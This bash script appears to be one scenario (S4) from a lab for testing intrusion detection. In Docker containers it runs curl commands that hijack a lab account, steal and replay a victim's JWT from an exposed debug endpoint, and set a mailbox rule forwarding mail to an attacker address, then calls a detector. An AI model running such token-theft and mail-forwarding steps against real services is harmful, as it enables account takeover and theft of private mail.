#!/bin/bash
# S4 - attack variant: token is stolen/replayed BEFORE the forwarding rule.
set -u
source "$(dirname "$0")/common.sh"

out=$(begin_result S4)
reset_lab

docker exec -i "$ATTACKER" bash -s <<'EOS'
set -e
BASE=http://172.26.0.2:8000

# B2 account hijack
curl -s -o /dev/null -c /tmp/s4_c.jar -X POST "$BASE/login" \
    --data-urlencode 'username=user01@datn.local' \
    --data-urlencode 'password=Us3r01_DATN!2026'
curl -s -o /dev/null -b /tmp/s4_c.jar -c /tmp/s4_c.jar \
    -X POST "$BASE/profile" --data-urlencode 'phone=+84-900-000-000'

# B4 first: steal and replay the victim token
curl -s "$BASE/debug/sessions" -o /tmp/s4_sessions.json
JWT=$(jq -r '.sessions[] | select(.type=="jwt" and .user_id=="user01@datn.local") | .token' \
    /tmp/s4_sessions.json | head -1)
echo "$JWT" >/tmp/s4_victim.jwt
curl -s -o /dev/null -H "Authorization: Bearer $JWT" "$BASE/api/me"

# B3 second: mailbox rule and forwarded message
curl -s -o /dev/null -b /tmp/s4_c.jar -c /tmp/s4_c.jar \
    -X POST "$BASE/mail/forward" --data-urlencode 'target=attacker@datn.local'
curl -s -o /dev/null -b /tmp/s4_c.jar -c /tmp/s4_c.jar \
    -X POST "$BASE/mail/send" \
    --data-urlencode 'to=user01@datn.local' \
    --data-urlencode 'subject=Forward test' \
    --data-urlencode 'body=forwarded body'
EOS

# B5 baseline password change + old-token replay
docker exec -i "$VICTIM" bash -s <<'EOS'
set -e
cd /home/ubuntu
./change_password_baseline.sh >/tmp/s4_pw.out 2>&1 || true
EOS

docker exec -i "$ATTACKER" bash -s <<'EOS'
set -e
JWT=$(cat /tmp/s4_victim.jwt)
curl -s -o /dev/null -H "Authorization: Bearer $JWT" \
    http://172.26.0.2:8000/api/me
EOS

run_detect "$out"
save_meta "$out" S4 attack "1 incident" '{"incidents":1}'
